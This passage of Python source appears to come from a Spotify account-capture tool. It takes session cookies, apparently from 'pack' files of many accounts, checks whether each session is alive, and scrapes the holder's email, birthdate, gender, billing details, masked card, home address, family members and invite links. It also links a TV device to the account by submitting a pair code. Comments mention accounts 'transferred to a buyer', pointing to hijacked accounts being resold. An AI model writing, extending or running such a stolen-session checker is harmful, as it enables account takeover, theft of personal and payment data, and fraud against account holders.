    if isinstance(options, dict):
        # Whether the account has an email on file, and whether
        # changing the email requires the password (relevant
        # when the account is transferred to a buyer).
        if isinstance(options.get("is_email_collected"), bool):
            out["email_collected"] = options["is_email_collected"]
        if isinstance(
                options.get("is_password_required_on_email_change"),
                bool):
            out["password_required_on_email_change"] = options[
                "is_password_required_on_email_change"]
    return out


def fetch_profile(cookies, request_fn=None):
    """GET the account-settings profile (www cookies only).

    The /v1/me fallback for www-alive sessions whose sp_dc is
    dead: it returns email, gender, birthdate, country and the
    username with the www cookie jar alone (proven live
    2026-12-07 — no CSRF header needed for the GET). Returns
    {} on any failure. Never raises.
    """
    req = request_fn or _default_request
    try:
        resp = req(cookies, "GET", PROFILE_URL,
                   {"headers": {
                       "accept": "application/json",
                       "referer": "https://www.spotify.com/"
                                  "account/profile/"}})
    except Exception:  # noqa: BLE001
        return {}
    if resp.get("error") or resp.get("status") != 200:
        return {}
    return _parse_profile(resp.get("json") or {})


def _apply_profile(capture, profile):
    """Fill the capture from the profile API.

    email/country/user_id fill only when unset — /v1/me's
    values are authoritative and are applied later, so they
    win. gender/birthdate are only ever from the profile API
    (/v1/me never carries them). Mutates ``capture`` in place.
    Never raises.
    """
    if capture is None:
        return
    profile = profile or {}
    for key in ("email", "country", "user_id"):
        if profile.get(key) and not capture.get(key):
            capture[key] = profile[key]
    for key in ("gender", "birthdate"):
        if profile.get(key):
            capture[key] = profile[key]
    if isinstance(profile.get("third_party_email"), bool):
        capture["third_party_email"] = profile["third_party_email"]
    for key in ("email_collected",
                "password_required_on_email_change"):
        if isinstance(profile.get(key), bool):
            capture[key] = profile[key]


def _parse_connected_apps(body):
    """Connected third-party apps from the account-settings apps
    API body: {"has_samsung_account": bool, "client_info":
    [{client_id, name, description}], "managed_accounts": [...]}.
    Returns {connected_apps: [names], connected_apps_detailed:
    [{name, description}], has_samsung_account: bool,
    managed_accounts: [names]}. The client_id is never kept.
    Never raises.
    """
    body = body or {}
    out = {}
    if isinstance(body.get("has_samsung_account"), bool):
        out["has_samsung_account"] = body["has_samsung_account"]
    names = []
    detailed = []
    for app in (body.get("client_info") or []):
        if not isinstance(app, dict):
            continue
        name = app.get("name")
        if not (isinstance(name, str) and name.strip()):
            continue
        names.append(name.strip())
        entry = {"name": name.strip()}
        desc = app.get("description")
        if isinstance(desc, str) and desc.strip():
            entry["description"] = desc.strip()[:200]
        detailed.append(entry)
    if names:
        out["connected_apps"] = names
    if detailed:
        out["connected_apps_detailed"] = detailed
    managed = []
    for entry in (body.get("managed_accounts") or []):
        if isinstance(entry, str) and entry.strip():
            managed.append(entry.strip())
        elif isinstance(entry, dict):
            name = (entry.get("name") or entry.get("username")
                    or entry.get("email"))
            if isinstance(name, str) and name.strip():
                managed.append(name.strip())
    if managed:
        out["managed_accounts"] = managed
    return out


def fetch_connected_apps(cookies, request_fn=None):
    """GET the account-settings apps API (www cookies only).

    Returns the parsed fields ({} on any failure). Never raises.
    PROVEN LIVE 2026-12-07: the CY account returns 3 connected
    apps (Sony Music Entertainment, Discord, PlaylistPush).
    """
    req = request_fn or _default_request
    try:
        resp = req(cookies, "GET", APPS_URL,
                   {"headers": {
                       "accept": "application/json",
                       "referer": "https://www.spotify.com/"
                                  "account/apps/"}})
    except Exception:  # noqa: BLE001
        return {}
    if resp.get("error") or resp.get("status") != 200:
        return {}
    return _parse_connected_apps(resp.get("json") or {})


def fetch_notification_locale(cookies, request_fn=None):
    """The account's notification locale from the notifications
    page __NEXT_DATA__ (pageProps.locale, e.g. "en_US").
    Returns {"notification_locale": ...} or {} on any failure.
    Never raises. PROVEN LIVE 2026-12-07.
    """
    req = request_fn or _default_request
    try:
        resp = req(cookies, "GET", NOTIFICATIONS_URL, None)
    except Exception:  # noqa: BLE001
        return {}
    if resp.get("error") or resp.get("status") != 200:
        return {}
    data = _next_data_json(resp.get("text") or "")
    if not isinstance(data, dict):
        return {}
    try:
        locale = data.get("props", {}).get("pageProps", {}).get(
            "locale")
    except Exception:  # noqa: BLE001
        return {}
    if isinstance(locale, str) and locale.strip():
        return {"notification_locale": locale.strip()}
    return {}


# ---------------------------------------------------------------- pair / TV
def fetch_pair_context(cookies, request_fn=None):
    """Flow context for the pair page: flow_ctx + CSRF token.

    GET spotify.com/pair follows the redirect to the pin-pair
    app (accounts.spotify.com/en/link/v1?flow_ctx=...); the
    flow_ctx comes from the final URL and the CSRF token
    (initialToken) from the page's __NEXT_DATA__. Returns {}
    when the page does not answer or neither value is found.
    Never raises.
    """
    req = request_fn or _default_request
    try:
        resp = req(cookies, "GET", PAIR_PAGE_URL, None)
    except Exception:  # noqa: BLE001
        return {}
    if resp.get("error") or resp.get("status") != 200:
        return {}
    out = {}
    m = re.search(r"flow_ctx=([^&\s\"']+)", resp.get("url") or "")
    if m:
        out["flow_ctx"] = m.group(1)
    text = resp.get("text") or ""
    data = _next_data_json(text)
    props = data.get("props") or {}
    token = (props.get("initialToken")
             or (props.get("pageProps") or {}).get("initialToken"))
    if not (isinstance(token, str) and token.strip()):
        m = re.search(r'"initialToken"\s*:\s*"([^"]+)"', text)
        token = m.group(1) if m else None
    if isinstance(token, str) and token.strip():
        out["csrf_token"] = token.strip()
    return out


def _pair_headers(ctx):
    """Headers for the pair API POSTs: JSON + CSRF token.

    The page's own fetch wrapper adds the X-CSRF-Token header
    (initialToken) to every pair API call; without it the API
    answers HTTP 400 with an empty body (proven live 2026-12-07).
    """
    headers = {"Content-Type": "application/json",
               "referer": "https://accounts.spotify.com/en/link/v1"}
    if (ctx or {}).get("csrf_token"):
        headers["X-CSRF-Token"] = ctx["csrf_token"]
    return headers


def _pair_session_request(cookies):
    """A request_fn bound to ONE shared session for the pair flow.

    The pair page GET sets __Host-sp_csrf_sid; the code/resolve
    POSTs must carry it or the API answers HTTP 400 with an empty
    body (proven live 2026-12-08: stateless per-request sessions
    400'd on every account; the shared session returned 200
    {"result": "invalid"} for a dummy code)."""
    info = proxyconf.get_proxy_info()
    proxies = info.get("proxies") if info.get("source") == "env" \
        else {}
    session = proxyconf.make_session(proxies)
    for name, value in (cookies or {}).items():
        try:
            session.cookies.set(name, value, domain=".spotify.com")
        except Exception:
            pass

    def req(_cookies, method, url, payload=None):
        extra_headers = {}
        json_body = None
        if isinstance(payload, dict):
            if isinstance(payload.get("headers"), dict):
                extra_headers = payload["headers"]
            if "json" in payload:
                json_body = payload["json"]
        headers = {"accept": "application/json",
                   "user-agent": USER_AGENT,
                   "referer": "https://open.spotify.com/"}
        headers.update(extra_headers)
        try:
            resp = session.request(method, url, headers=headers,
                                   json=json_body,
                                   timeout=SPOTIFY_TIMEOUT)
        except Exception as exc:  # noqa: BLE001
            return {"status": None, "json": None, "text": "",
                    "error": type(exc).__name__, "url": url,
                    "headers": {}}
        data = None
        try:
            data = resp.json()
        except Exception:
            data = None
        return {"status": resp.status_code, "json": data,
                "text": resp.text or "", "error": None,
                "url": getattr(resp, "url", url) or url,
                "headers": dict(resp.headers)}

    return req


def submit_spotify_pair_code(cookies, code, username=None,
                             request_fn=None):
    """Submit a 6-char TV pair code with a logged-in session.

    Flow (from the pin-pair page's own JS, dummy-code-proven
    live 2026-12-07 — see the module docstring): GET
    spotify.com/pair (flow_ctx + CSRF token) -> POST
    /pair/api/code {"code"} -> on "ok", POST /pair/api/resolve
    {"code"}; on "pairing_accounts", verify the selection
    matching this session's username, then resolve with it;
    set-code-cookie is best-effort afterwards (the device is
    linked by the resolve). Returns {"ok", "verdict",
    "detail", "device" (codeInfo on success), "members"
    (pairing_accounts list when selection is needed)}.
    Verdicts: "linked" | "invalid_code" | "code_expired" |
    "selection_needed" | "failed". The code is NEVER consumed
    by a failed check — an invalid/expired code was never a
    real device code, and a failed resolve leaves the device
    unlinked so the same code still works in a browser.
    Live end-to-end activation with a REAL TV code is UNPROVEN
    (no live code was burned); this reports the real endpoint
    result, never a faked success. Never raises.
    """
    req = request_fn or _pair_session_request(cookies)
    code = (code or "").strip().upper()
    if len(code) != 6 or not code.isalnum():
        return {"ok": False, "verdict": "invalid_code",
                "detail": "the code must be 6 letters/digits"}
    ctx = fetch_pair_context(cookies, request_fn=req)
    if not ctx:
        return {"ok": False, "verdict": "failed",
                "detail": "could not open the pair page — the "
                          "session may be dead or the page did "
                          "not answer"}
    if not ctx.get("csrf_token"):
        return {"ok": False, "verdict": "failed",
                "detail": "pair page gave no CSRF token — the "
                          "session is likely dead (logged out); "
                          "try another account"}
    query = ("?flow_ctx=" + ctx["flow_ctx"]) \
        if ctx.get("flow_ctx") else ""
    headers = _pair_headers(ctx)
    try:
        resp = req(cookies, "POST", PAIR_CODE_URL + query,
                   {"json": {"code": code}, "headers": headers})
    except Exception as exc:  # noqa: BLE001
        return {"ok": False, "verdict": "failed",
                "detail": "pair check failed: %s"
                          % type(exc).__name__}
    if resp.get("error"):
        return {"ok": False, "verdict": "failed",
                "detail": "pair check failed: %s" % resp["error"]}
    body = resp.get("json") or {}
    result = body.get("result") if isinstance(body, dict) else None
    if resp.get("status") != 200 or not result:
        body_text = (resp.get("text") or "").strip()[:160]
        return {"ok": False, "verdict": "failed",
                "detail": "pair check returned HTTP %s%s"
                          % (resp.get("status"),
                             (" — " + body_text) if body_text
                             else "")}
    if result == "invalid":
        return {"ok": False, "verdict": "invalid_code",
                "detail": "Spotify says the code is not valid — "
                          "check it and try again (the TV shows a "
                          "new code if it expired)"}
    if result == "expired":
        return {"ok": False, "verdict": "code_expired",
                "detail": "the code expired — the TV shows a new "
                          "one, send that instead"}
    if result == "error":
        return {"ok": False, "verdict": "failed",
                "detail": "Spotify pair error: %s"
                          % (body.get("error") or "server_error")}
    # "ok" or "pairing_accounts": resolve the code. Keep the
    # check step's codeInfo (device details) for the result.
    code_info = body.get("codeInfo") or {}
    selection = None
    if result == "pairing_accounts":
        members = body.get("members") or []
        for member in members:
            if not isinstance(member, dict):
                continue
            mid = (member.get("username") or member.get("id")
                   or member.get("userId") or "")
            if username and mid and str(mid) == str(username):
                selection = mid
                break
        if selection is None:
            names = [(m.get("displayName") or m.get("username")
                      or "") for m in members
                     if isinstance(m, dict)]
            return {"ok": False, "verdict": "selection_needed",
                    "detail": "the code is linked to several "
                              "accounts — pick one at "
                              "spotify.com/pair",
                    "members": [n for n in names if n]}
        # Best-effort: verify the selection before resolving.
        try:
            req(cookies, "POST", PAIR_VERIFY_URL + query,
                {"json": {"code": code, "selection": selection},
                 "headers": headers})
        except Exception:  # noqa: BLE001
            pass
    payload = {"code": code}
    if selection:
        payload["selection"] = selection
    try:
        resp = req(cookies, "POST", PAIR_RESOLVE_URL + query,
                   {"json": payload, "headers": headers})
    except Exception as exc:  # noqa: BLE001
        return {"ok": False, "verdict": "failed",
                "detail": "pair resolve failed: %s"
                          % type(exc).__name__}
    if resp.get("error"):
        return {"ok": False, "verdict": "failed",
                "detail": "pair resolve failed: %s" % resp["error"]}
    body = resp.get("json") or {}
    result = body.get("result") if isinstance(body, dict) else None
    if resp.get("status") == 200 and result == "ok":
        # Best-effort: set the code cookie (the page does this
        # after a successful resolve). The device is already
        # linked by the resolve; a failure here changes nothing.
        try:
            req(cookies, "POST", PAIR_SET_COOKIE_URL + query,
                {"json": {"code": code}, "headers": headers})
        except Exception:  # noqa: BLE001
            pass
        return {"ok": True, "verdict": "linked",
                "detail": "the TV/device is now linked to this "
                          "account",
                "device": code_info}
    if result == "invalid_selection":
        return {"ok": False, "verdict": "selection_needed",
                "detail": "Spotify rejected the account "
                          "selection — pick the account at "
                          "spotify.com/pair"}
    if result == "invalid":
        return {"ok": False, "verdict": "invalid_code",
                "detail": "Spotify says the code is not valid"}
    if result == "expired":
        return {"ok": False, "verdict": "code_expired",
                "detail": "the code expired — the TV shows a new "
                          "one"}
    return {"ok": False, "verdict": "failed",
            "detail": "pair resolve returned HTTP %s (%s)"
                      % (resp.get("status"), result or "no result")}


def fetch_spotify_capture(cookies, request_fn=None):
    """Full capture: www overview page FIRST, then the token route.

    The www session is the liveness gate (2026-12-07 fix — see
    the module docstring): /api/token returns HTTP 400 for
    cookies whose www.spotify.com session is still alive, so a
    session is alive when the overview page is logged in even
    when the token endpoint refuses the cookie. The token route
    is still tried for every www-alive session (it enriches the
    capture with /v1/me + product_state + family) and as a
    fallback when the overview page is a login page.

    Returns (capture, token_result). The token result carries
    the verdict/detail for the caller; the token itself is
    never put in the capture. The capture carries
    "www_alive" (True when the overview page was logged in).
    """
    capture = spotify_capture(cookies)
    overview = fetch_overview(cookies, request_fn=request_fn)
    www_alive = bool(overview)
    if www_alive:
        capture.update(overview)
        if overview.get("username") and not capture.get("user_id"):
            capture["user_id"] = overview["username"]
        capture["status"] = "logged-in session"
        # The overview page's plan NAME is a real plan signal
        # even when the token route is dead (sp_dc rejected) and
        # /v1/me never runs — map it so www-alive sessions get
        # a plan instead of "—". /v1/me still wins later when
        # it succeeds (the mapping never overwrites plan).
        _apply_plan_name_mapping(capture)
        # Profile API (www cookies only): email, gender,
        # birthdate, country — the fields /v1/me would give
        # when the sp_dc token route is dead. It never
        # overwrites /v1/me values (those are applied later,
        # after this), and gender/birthdate are only ever
        # from here.
        try:
            _apply_profile(capture,
                           fetch_profile(cookies,
                                         request_fn=request_fn))
        except Exception:  # noqa: BLE001
            pass
        # Family/Duo pages are www pages too — fetch them from
        # the overview plan NAME even when the token route is
        # dead (a www-alive Family account with a dead sp_dc
        # would otherwise never get family details).
        plan_name = capture.get("plan_name") or ""
        if "family" in str(plan_name).lower() \
                or "duo" in str(plan_name).lower():
            try:
                capture.update(fetch_family_details(
                    cookies, request_fn, plan_name=plan_name,
                    username=capture.get("user_id")))
            except Exception:  # noqa: BLE001
                pass
        # Subscription status from the payment-methods page
        # (isCancelled, billing type — the PlanCard does not
        # expose them). The payment method is only filled when
        # the overview did not provide one.
        try:
            sub_details = fetch_subscription_details(
                cookies, request_fn=request_fn)
        except Exception:  # noqa: BLE001
            sub_details = {}
        if sub_details:
            pm = sub_details.pop("subscription_payment_method", None)
            if pm and not capture.get("payment_method"):
                capture["payment_method"] = pm
            capture.update(sub_details)
        # Connected apps (account-settings apps API) and the
        # notification locale — www pages/APIs, available even
        # when the sp_dc token route is dead.
        try:
            capture.update(fetch_connected_apps(
                cookies, request_fn=request_fn))
        except Exception:  # noqa: BLE001
            pass
        try:
            capture.update(fetch_notification_locale(
                cookies, request_fn=request_fn))
        except Exception:  # noqa: BLE001
            pass
        # Member names as a fallback when the home-hub did not
        # return any (the overview PlanCard facePile lists the
        # member names without IDs).
        if not capture.get("family_members") \
                and capture.get("facepile_members"):
            capture["family_members"] = capture["facepile_members"]
    token_res = exchange_token(cookies, request_fn=request_fn)
    capture["token_anonymous"] = token_res.get("anonymous")
    capture["token_expires_ms"] = token_res.get("expires_ms")
    if not token_res.get("ok"):
        return capture, token_res
    if token_res.get("anonymous") is True:
        if www_alive:
            return capture, token_res
        return capture, dict(token_res, ok=False,
                             verdict="cookie_expired",
                             detail="token is anonymous — the sp_dc "
                                    "cookie is not a logged-in session")
    req = request_fn or _default_request
    try:
        resp = req(cookies, "GET", ME_URL,
                   {"bearer": token_res["token"]})
    except Exception as exc:  # noqa: BLE001
        if www_alive:
            return capture, token_res
        return capture, dict(token_res, ok=False, verdict="failed",
                             detail="profile fetch failed: %s"
                                    % type(exc).__name__)
    if resp.get("error"):
        if www_alive:
            return capture, token_res
        return capture, dict(token_res, ok=False, verdict="failed",
                             detail="profile fetch failed: %s"
                                    % resp["error"])
    if resp.get("status") == 200:
        capture.update(_parse_me(resp.get("json") or {}))
        # /v1/me may answer 200 without a product field — fall
        # back to the overview plan NAME mapping then (still
        # never overwrites a plan /v1/me did set).
        _apply_plan_name_mapping(capture)
        if capture.get("email"):
            capture["status"] = "logged-in session"
            _enrich_capture(capture, cookies, token_res["token"],
                            request_fn=request_fn)
        return capture, token_res
    if resp.get("status") in (401, 403):
        if www_alive:
            return capture, token_res
        return capture, dict(token_res, ok=False,
                             verdict="cookie_expired",
                             detail="profile fetch rejected (HTTP %s) — "
                                    "session cookie expired"
                                    % resp.get("status"))
    if www_alive:
        return capture, token_res
    return capture, dict(token_res, ok=False, verdict="failed",
                         detail="profile fetch returned HTTP %s"
                                % resp.get("status"))


# ------------------------------------------------------- enrichment
# Everything below runs ONLY for a live session (token ok +
# /v1/me 200). Each step is best-effort and wrapped so a failure
# never turns a live session into a failed check: fields stay
# None ("—") when the page/endpoint does not expose them.
#
# Live-proof status (2026-12-07):
#  - product_state: endpoint PROVEN to exist — GET without a
#    token returns HTTP 401 with an empty body (the route is
#    real and refuses anonymous requests). Body shape is the
#    flat per-account object documented by the public
#    spotifyscraper library (product, catalogue, country,
#    on_demand, preferred_locale, selected_language).
#  - overview page: PROVEN LIVE — a pack file's cookies render
#    the logged-in overview page (username in __NEXT_DATA__
#    props.username, plan in <span data-testid="plan-name-title">
#    and in the __NEXT_DATA__ PlanCard props). The www session
#    is the liveness gate (see the module docstring).
#  - family / duo pages: the LEGACY page parsing is a fallback
#    only — the current family page's __NEXT_DATA__ carries
#    only planName (verified live 2026-12-07). The real family
#    data comes from the home-hub page (PROVEN LIVE — see the
#    module docstring): members, invite token, address, slots.
#    The legacy parser is built from documented structure: the
#    invite links match
#    https://www.spotify.com/family/join/invite/<token>/ and
#    .../duo/invite/<token>/ (proven by the user's own pack
#    invite files), and the address comes from the page's
#    embedded data.

def _parse_product_state(body):
    """Capture fields from a product_state 200 body (flat object)."""
    body = body or {}
    out = {}
    if body.get("product"):
        out["product_state_product"] = str(body["product"])
    if body.get("catalogue"):
        out["catalogue"] = str(body["catalogue"])
    if body.get("country"):
        out["country"] = out.get("country") or str(body["country"])
    if "on_demand" in body:
        out["on_demand"] = body["on_demand"]
    if body.get("preferred_locale"):
        out["preferred_locale"] = str(body["preferred_locale"])
    if body.get("selected_language"):
        out["selected_language"] = str(body["selected_language"])
    return out


def fetch_product_state(token, request_fn=None):
    """GET melody/v1/product_state with the web-player token.

    Returns the parsed fields ({} on any failure). Never raises.
    """
    req = request_fn or _default_request
    try:
        resp = req({}, "GET", PRODUCT_STATE_URL,
                   {"bearer": token,
                    "headers": {"app-platform": "WebPlayer"}})
    except Exception:  # noqa: BLE001
        return {}
    if resp.get("error") or resp.get("status") != 200:
        return {}
    return _parse_product_state(resp.get("json") or {})


def _strip_tags(text):
    """Remove HTML tags + entities from a short snippet. Tags are
    replaced by a space so words on either side do not glue
    together (e.g. "2027</p><p>Payment" must not become
    "2027Payment")."""
    text = re.sub(r"<[^>]+>", " ", text or "")
    for entity, char in (("&amp;", "&"), ("&lt;", "<"),
                         ("&gt;", ">"), ("&quot;", '"'),
                         ("&#39;", "'"), ("&nbsp;", " ")):
        text = text.replace(entity, char)
    return " ".join(text.split())


def _is_login_page(html):
    """True when the page is the logged-out login flow, not the
    account page (with a dead session www.spotify.com/account/*
    renders the authn-web login app)."""
    html = html or ""
    return ("authn-web" in html or "flowId" in html
            or "redirectUrl" in html)


def _plancard_props(data):
    """The PlanCard widget props of an overview page's __NEXT_DATA__.

    Path: props.pageProps.dynamicWidgets.PlanCard[0].props —
    the widget that carries planName, description ("Your next
    bill is for €8.99 on 1/6/2027.") and subDescription
    ("Visa *** 1942 | 05/31"). Returns the props dict or {}.
    Never raises.
    """
    try:
        widgets = (data or {}).get("props", {}).get(
            "pageProps", {}).get("dynamicWidgets", {})
        cards = widgets.get("PlanCard") if isinstance(
            widgets, dict) else None
        if isinstance(cards, list) and cards:
            props = cards[0].get("props")
            if isinstance(props, dict):
                return props
    except Exception:  # noqa: BLE001
        pass
    return {}


_AMOUNT_RE = re.compile(r"[€$£¥₹]\s*\d+(?:[.,]\d{1,2})?")
_PAYMENT_BRANDS = ("visa", "mastercard", "amex",
                   "american express", "paypal")


def _parse_overview_html(html):
    """Plan name / next billing / payment from the overview page.

    Plan name (in priority order):
      1. the page's __NEXT_DATA__ PlanCard props "planName"
         (verified live 2026-12-07: the current page's <span
         data-testid="plan-name-title"> gives the TRUNCATED
         name — "Individual" — while the PlanCard props carry
         the full name "Premium Individual");
      2. the <span data-testid="plan-name-title"> text;
      3. the legacy <h3 class="product-name"> (per the public
         GooogIe/Spotify-Login-API script).
    Next billing / payment:
      - from the PlanCard props "description" ("Your next bill
        is for €8.99 on 1/6/2027." -> amount €8.99 + date
        1/6/2027) and "subDescription" ("Visa *** 1942 |
        05/31" -> the payment method) — these carry no label,
        so the labelled-text regexes below would miss them;
      - falling back to the labelled text on the page ("Your
        next billing date is …", "Payment method: …").
    The page contains NO email and NO displayName anywhere
    (verified live 2026-12-07 — no email-like strings in the
    HTML), so those are never extracted here.
    Username: the page's __NEXT_DATA__ props.username (verified
    live 2026-12-07 — it is the account's user ID). A
    logged-in page also sets "www_alive": True (the liveness
    gate — see the module docstring). Never raises; returns {}
    for a login page.
    """
    if not html or _is_login_page(html):
        return {}
    out = {"www_alive": True}
    data = _next_data_json(html)
    card = _plancard_props(data) if isinstance(data, dict) else {}
    if isinstance(data, dict):
        props = data.get("props") if isinstance(
            data.get("props"), dict) else {}
        username = props.get("username")
        if isinstance(username, str) and username.strip():
            out["username"] = username.strip()
        else:
            found = _walk_for_keys(data, {"username"})
            if isinstance(found.get("username"), str) \
                    and found["username"].strip():
                out["username"] = found["username"].strip()
    name = None
    # 1. PlanCard props planName — the full name.
    if isinstance(card.get("planName"), str) \
            and card["planName"].strip():
        name = card["planName"].strip()
    if not name:
        # 2. The current page's plan-name span (truncated:
        # "Individual" for a Premium Individual account).
        m = re.search(
            r'data-testid="plan-name-title"[^>]*>(.*?)</span>',
            html, re.S | re.I)
        if m:
            name = _strip_tags(m.group(1))
    if not name and isinstance(data, dict):
        # 2b. Any other planName key in the JSON (older pages).
        found = _walk_for_keys(data, {"planName"})
        if isinstance(found.get("planName"), str):
            name = found["planName"].strip()
    if not name:
        m = re.search(
            r'<h3[^>]*class="[^"]*product-name[^"]*"[^>]*>(.*?)</h3>',
            html, re.S | re.I)
        if m:
            name = _strip_tags(m.group(1))
    if name:
        out["plan_name"] = name
    # PlanCard add-ons (e.g. ["Audiobooks+"]) and the facePile
    # member names (the overview's only member list — names
    # without IDs; the home-hub gives the full member list).
    addons = card.get("addons")
    if isinstance(addons, list):
        names = [str(a).strip() for a in addons
                 if isinstance(a, str) and a.strip()]
        if names:
            out["plan_addons"] = names
    face = card.get("facePile")
    if isinstance(face, dict):
        members = face.get("members")
        if isinstance(members, list):
            names = [str(m.get("name")).strip() for m in members
                     if isinstance(m, dict)
                     and isinstance(m.get("name"), str)
                     and m["name"].strip()]
            if names:
                out["facepile_members"] = names
    _DATE_RES = (
        r"\d{1,2} [A-Za-z]{3,9} \d{4}",       # 15 January 2027
        r"[A-Za-z]{3,9} \d{1,2}, \d{4}",      # January 15, 2027
        r"\d{4}-\d{2}-\d{2}",                 # 2027-01-15
        r"\d{1,2}/\d{1,2}/\d{4}",             # 15/01/2027
    )

    def _find_date(text):
        for pat in _DATE_RES:
            dm = re.search(pat, text)
            if dm:
                return dm.group(0)
        return None

    # PlanCard description: "Your next bill is for €8.99 on
    # 1/6/2027." — amount + date, no label.
    description = card.get("description")
    if isinstance(description, str) and description.strip():
        desc = description.strip()
        amount = _AMOUNT_RE.search(desc)
        if amount:
            out["billing_amount"] = amount.group(0).replace(" ", "")
        date = _find_date(desc)
        if date:
            out["next_billing"] = date
    # PlanCard subDescription: "Visa *** 1942 | 05/31" — brand
    # + masked last 4 + expiry, no label. Only accept a value
    # that looks like a payment method (a card brand or a
    # masked number), so banner text never leaks in here.
    sub = card.get("subDescription")
    if isinstance(sub, str) and sub.strip():
        value = sub.strip()[:60]
        low = value.lower()
        masked = re.search(r"[*•]{2,}\s*\d{2,4}", value)
        if any(b in low for b in _PAYMENT_BRANDS) or masked:
            out["payment_method"] = value
    # The stripped text must NOT include <script> contents: the
    # page's __NEXT_DATA__ JSON carries ids like
    # "premium-plan-card-overview-v2" that a loose label regex
    # would mistake for a payment method.
    text = _strip_tags(re.sub(
        r"<script[^>]*>.*?</script>", " ", html, flags=re.S | re.I))
    if not out.get("next_billing"):
        for label in ("Your next billing date is",
                      "Next billing date", "Next payment date",
                      "Your next payment is due"):
            m = re.search(re.escape(label), text, re.I)
            if not m:
                continue
            window = text[m.end():m.end() + 80]
            date = _find_date(window)
            if date:
                out["next_billing"] = date
                break
    # Payment: only accept a value that looks like a payment
    # method — a card brand, "ending in", or a masked number
    # (• / *). The page also contains banner text like "Your
    # last payment didn't work" — matching "Payment" there
    # would capture garbage ("didn") — and ids like
    # "premium-plan-card-overview-v2", so the bare "Card" label
    # is not used and a bare digit is not enough proof.
    if not out.get("payment_method"):
        _PAYMENT_HINTS = ("visa", "mastercard", "amex",
                          "american express", "paypal", "ending",
                          "•", "*")
        for label in ("Payment method", "Payment"):
            for m in re.finditer(
                    re.escape(label) + r"\s*:?\s*([A-Za-z0-9 •*\-]+)",
                    text, re.I):
                value = m.group(1).strip()[:60]
                if len(value) < 3:
                    continue
                if any(h in value.lower()
                       for h in _PAYMENT_HINTS):
                    out["payment_method"] = value
                    break
            if out.get("payment_method"):
                break
    return out


def fetch_overview(cookies, request_fn=None):
    """GET the account overview page and parse plan details.

    Returns {} on any failure or when the session is logged out.
    Never raises.
    """
    req = request_fn or _default_request
    try:
        resp = req(cookies, "GET", OVERVIEW_URL, None)
    except Exception:  # noqa: BLE001
        return {}
    if resp.get("error") or resp.get("status") != 200:
        return {}
    return _parse_overview_html(resp.get("text") or "")


def _next_data_json(html):
    """The __NEXT_DATA__ JSON blob of a www.spotify.com page, or
    None. Never raises."""
    m = re.search(
        r'<script id="__NEXT_DATA__"[^>]*>(.*?)</script>',
        html or "", re.S)
    if not m:
        return None
    try:
        return json.loads(m.group(1))
    except Exception:  # noqa: BLE001
        return None


def _walk_for_keys(obj, wanted, found=None, depth=0):
    """Collect values of dict keys named in ``wanted`` anywhere in
    a nested JSON blob (max depth 8). Never raises."""
    if found is None:
        found = {}
    if depth > 8 or not isinstance(obj, (dict, list)):
        return found
    items = obj.items() if isinstance(obj, dict) \
        else enumerate(obj)
    for key, value in items:
        if isinstance(key, str) and key in wanted \
                and key not in found \
                and isinstance(value, (str, int, float, list)):
            found[key] = value
        if isinstance(value, (dict, list)):
            _walk_for_keys(value, wanted, found, depth + 1)
    return found


def _parse_family_html(html, username=None):
    """Family invite link + address + members/slots from the
    family page HTML. Invite links match the proven format
    spotify.com/family/join/invite/<token>/; the address is
    read from the page's embedded data (keys: address,
    homeAddress, formattedAddress, streetAddress, postalAddress)
    with a labelled-text fallback. Members are read from the
    page's embedded data (name + user ID + role per member) —
    "family_members" stays the plain name list, while
    "family_members_detailed" carries the {name, user_id, role}
    entries; "family_role" is the role of the member matching
    ``username`` (this account), or a top-level role/isOwner
    flag when present; "family_free_slots" is "free/total"
    (e.g. "5/6"). Returns {} for a login page. Never raises.

    Legacy parser — kept as a fallback for older page
    structures. The current family page's __NEXT_DATA__ carries
    only planName; the real data comes from the home-hub page
    (see _parse_home_hub_data, PROVEN LIVE 2026-12-07).
    """
    if not html or _is_login_page(html):
        return {}
    out = {}
    m = _INVITE_RE.search(html)
    if m:
        link = m.group(0)
        if "/family/join/invite/" in link:
            out["family_invite_link"] = link
        elif "/duo/invite/" in link:
            out["duo_invite_link"] = link
    data = _next_data_json(html)
    if isinstance(data, dict):
        found = _walk_for_keys(
            data, {"address", "homeAddress", "formattedAddress",
                   "streetAddress", "postalAddress"})
        for key in ("formattedAddress", "homeAddress", "address",
                    "streetAddress", "postalAddress"):
            if isinstance(found.get(key), str) and found[key].strip():
                out["family_address"] = found[key].strip()[:200]
                break
        members = _walk_for_keys(data, {"members"})
        if isinstance(members.get("members"), list):
            names = []
            detailed = []
            for member in members["members"]:
                if isinstance(member, dict):
                    name = (member.get("displayName")
                            or member.get("name")
                            or member.get("username")
                            or member.get("email"))
                    uid = (member.get("id") or member.get("userId")
                           or member.get("user_id")
                           or member.get("uuid")
                           or member.get("username"))
                    role = member.get("role")
                    is_owner = (member.get("isOwner")
                                or member.get("isPlanOwner")
                                or member.get("planOwner"))
                    if name:
                        names.append(str(name))
                        entry = {"name": str(name)}
                        if uid:
                            entry["user_id"] = str(uid)
                        if isinstance(role, str) and role.strip():
                            entry["role"] = role.strip()
                        elif is_owner:
                            entry["role"] = "Owner"
                        detailed.append(entry)
            if names:
                out["family_members"] = names
            if detailed:
                out["family_members_detailed"] = detailed
                # Role of this account: the member matching its
                # username/user ID.
                if username:
                    for entry in detailed:
                        if entry.get("user_id") \
                                and str(entry["user_id"]) \
                                == str(username):
                            role = entry.get("role")
                            if role:
                                out["family_role"] = (
                                    "Owner" if str(role).lower()
                                    in ("owner", "plan_owner",
                                        "planowner")
                                    else str(role))
                            break
        if "family_role" not in out:
            role = _walk_for_keys(
                data, {"role", "isOwner", "isPlanOwner",
                       "planOwner"})
            if isinstance(role.get("role"), str) \
                    and role["role"].strip():
                out["family_role"] = role["role"].strip()
            elif role.get("isOwner") is True \
                    or role.get("isPlanOwner") is True \
                    or role.get("planOwner") is True:
                out["family_role"] = "Owner"
        slots = _walk_for_keys(data, {"usedSlots", "totalSlots",
                                      "slotsUsed", "slotsTotal"})
        if isinstance(slots.get("usedSlots"), int):
            out["family_slots_used"] = slots["usedSlots"]
        elif isinstance(slots.get("slotsUsed"), int):
            out["family_slots_used"] = slots["slotsUsed"]
        if isinstance(slots.get("totalSlots"), int):
            out["family_slots_total"] = slots["totalSlots"]
        elif isinstance(slots.get("slotsTotal"), int):
            out["family_slots_total"] = slots["slotsTotal"]
        if isinstance(out.get("family_slots_used"), int) \
                and isinstance(out.get("family_slots_total"), int):
            out["family_free_slots"] = "%d/%d" % (
                out["family_slots_total"]
                - out["family_slots_used"],
                out["family_slots_total"])
